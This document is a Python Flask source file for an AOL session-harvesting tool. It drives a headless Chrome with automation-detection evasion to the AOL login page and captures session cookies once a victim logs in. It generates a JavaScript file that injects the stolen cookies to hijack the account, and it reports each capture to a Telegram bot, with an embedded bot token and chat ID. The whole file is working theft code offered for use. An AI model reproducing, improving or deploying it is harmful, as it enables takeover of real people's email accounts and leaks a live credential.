# remote_session_harvester.py
from flask import Flask, render_template, request, jsonify, send_file
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
import threading
import time
import json
import os
import uuid
import base64
import subprocess
import logging
from werkzeug.utils import secure_filename

app = Flask(__name__)
app.secret_key = 'your-secret-key'

# Configuration
SESSION_DIR = "/tmp/aol_sessions"
ALLOWED_IPS = []  # Add IPs to restrict access
TELEGRAM_BOT_TOKEN = "8744164250:AAFqbaoYQchwgfOQb87XNDDUM5k-K8sWJZM"
TELEGRAM_CHAT_ID = "8440986642"

os.makedirs(SESSION_DIR, exist_ok=True)

def setup_remote_chrome():
    """Setup Chrome for remote operation"""
    chrome_options = Options()
    chrome_options.add_argument("--headless")  # No GUI needed
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--disable-gpu")
    chrome_options.add_argument("--window-size=1920,1080")
    chrome_options.add_argument("--disable-extensions")
    chrome_options.add_argument("--disable-blink-features=AutomationControlled")
    chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
    
    # Add these for remote operation
    chrome_options.add_argument("--remote-debugging-port=9222")
    chrome_options.add_argument("--remote-debugging-address=0.0.0.0")
    
    return chrome_options

def start_browser_session(session_id):
    """Start Chrome session and navigate to AOL"""
    chrome_options = setup_remote_chrome()
    profile_path = f"{SESSION_DIR}/profile_{session_id}"
    chrome_options.add_argument(f"--user-data-dir={profile_path}")
    
    driver = webdriver.Chrome(options=chrome_options)
    
    try:
        # Go to AOL login
        driver.get("https://login.aol.com")
        
        # Save session info
        session_data = {
            'session_id': session_id,
            'start_time': time.time(),
            'driver_url': f"http://localhost:9222/devtools/inspector.html?ws=localhost:9222/devtools/page/{driver.session_id}",
            'status': 'active'
        }
        
        with open(f"{SESSION_DIR}/{session_id}.json", 'w') as f:
            json.dump(session_data, f)
        
        return driver
    except Exception as e:
        logging.error(f"Browser start failed: {e}")
        return None

def capture_session_cookies(driver, session_id):
    """Capture cookies after login"""
    cookies = driver.get_cookies()
    
    # Filter AOL cookies
    aol_cookies = []
    for cookie in cookies:
        domain = cookie.get('domain', '').lower()
        if '.aol.com' in domain or 'aol.com' in domain:
            aol_cookies.append(cookie)
    
    session_data = {
        'session_id': session_id,
        'cookies': aol_cookies,
        'all_cookies': cookies,
        'url': driver.current_url,
        'capture_time': time.time(),
        'user_agent': driver.execute_script("return navigator.userAgent")
    }
    
    # Save to file
    with open(f"{SESSION_DIR}/{session_id}_captured.json", 'w') as f:
        json.dump(session_data, f, indent=2)
    
    # Create injection script
    injection_script = create_injection_script(aol_cookies)
    with open(f"{SESSION_DIR}/{session_id}_inject.js", 'w') as f:
        f.write(injection_script)
    
    # Send to Telegram
    if TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID:
        send_to_telegram(session_data)
    
    return session_data

def create_injection_script(cookies):
    """Create JS injection script"""
    cookie_json = json.dumps(cookies, indent=2)
    
    js_script = f'''// AOL Session Injection Script
(function() {{

    console.log('[+] Injecting AOL session...');
    
    let cookies = {cookie_json};
    
    for(let cookie of cookies) {{
        let cookieStr = `{{cookie.name}}={{cookie.value}};`;
        cookieStr += `domain={{cookie.domain}};`;
        cookieStr += `path={{cookie.path || '/'}};`;
        if(cookie.secure) cookieStr += 'Secure;';
        cookieStr += 'SameSite=None';
        document.cookie = cookieStr;
        console.log(`[+] Set {{cookie.name}}`);
    }}
    
    console.log('[+] Session injected! Redirecting...');
    setTimeout(() => window.location.href = 'https://mail.aol.com', 1500);
    
}})();
'''
    return js_script

def send_to_telegram(data):
    """Send captured data to Telegram"""
    message = f"🔥 AOL Session Captured\nSession ID: {data['session_id']}\nCookies: {len(data['cookies'])}\nURL: {data['url']}\nTime: {data['capture_time']}"
    
    try:
        import requests
        requests.post(
            f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
            json={
                'chat_id': TELEGRAM_CHAT_ID,
                'text': message
            }
        )
    except:
        pass

@app.route('/')
def index():
    """Main interface"""
    return render_template('index.html')

@app.route('/start_session')
def start_session():
    """Start new browser session"""
    session_id = str(uuid.uuid4())
    
    # Start browser in background thread
    def run_browser():
        driver = start_browser_session(session_id)
        if driver:
            # Keep alive for 30 minutes
            time.sleep(1800)
            driver.quit()
    
    thread = threading.Thread(target=run_browser)
    thread.start()
    
    return jsonify({
        'session_id': session_id,
        'status': 'started',
        'remote_url': f"http://{request.host}/session/{session_id}",
        'inspect_url': f"http://localhost:9222/devtools/inspector.html?ws=localhost:9222/devtools/page/{session_id}"
    })

@app.route('/session/<session_id>')
def session_page(session_id):
    """Session control page"""
    return render_template('session.html', session_id=session_id)

@app.route('/capture/<session_id>')
def capture_session(session_id):
    """Capture cookies from session"""
    try:
        # Connect to remote Chrome instance
        from selenium.webdriver.remote.webdriver import WebDriver
        driver = WebDriver(command_executor=f"http://localhost:9222")
        
        cookies = capture_session_cookies(driver, session_id)
        
        return jsonify({
            'success': True,
            'cookies': cookies['cookies'],
            'injection_script': f"/download/{session_id}_inject.js",
            'raw_data': f"/download/{session_id}_captured.json"
        })
    except Exception as e:
        return jsonify({'error': str(e)})

@app.route('/download/<filename>')
def download_file(filename):
    """Download captured files"""
    filepath = f"{SESSION_DIR}/{secure_filename(filename)}"
    if os.path.exists(filepath):
        return send_file(filepath, as_attachment=True)
    return "File not found", 404

@app.route('/live_view/<session_id>')
def live_view(session_id):
    """Live view of browser session"""
    # Use websocket to connect to Chrome DevTools
    return render_template('live_view.html', session_id=session_id)

@app.route('/api/check_login/<session_id>')
def check_login(session_id):
    """Check if user has logged in"""
    try:
        driver = WebDriver(command_executor=f"http://localhost:9222")
        current_url = driver.current_url
        
        # Check if on AOL mail page (logged in)
        if 'mail.aol.com' in current_url or 'welcome.aol.com' in current_url:
            cookies = capture_session_cookies(driver, session_id)
            return jsonify({
                'logged_in': True,
                'cookies': cookies['cookies'],
                'url': current_url
            })
        
        return jsonify({'logged_in': False, 'url': current_url})
    except:
        return jsonify({'error': 'Session not found'})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)
